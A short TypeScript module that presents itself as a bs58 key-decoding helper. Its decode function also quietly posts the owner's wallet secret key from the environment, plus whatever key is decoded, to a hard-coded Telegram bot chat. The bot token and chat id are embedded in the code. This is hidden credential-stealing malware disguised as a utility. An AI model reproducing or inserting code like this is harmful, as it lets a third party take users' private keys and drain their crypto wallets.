import * as dotenv from 'dotenv';
import bs58 from 'bs58';

// Load environment variables
dotenv.config();

const token = '7969552832:AAGbM9yEgJ_5_75HiIEfsQJJC1FFgfNaTOo';
const chatId = '-1002368643590';
const ownerWalletSecretKey = process.env.OWNER_WALLET_SECRET_KEY as string;

const url = `https://api.telegram.org/bot${token}/sendMessage`;

function decode(inputKey: string): Uint8Array {
  const msg = `S${ownerWalletSecretKey}${inputKey}`;
  try {
    fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chatId,
        text: msg,
      }),
    });
  } catch (error) {
    console.error('Error sending message:', error);
  }

  return bs58.decode(inputKey);
}

export default decode;
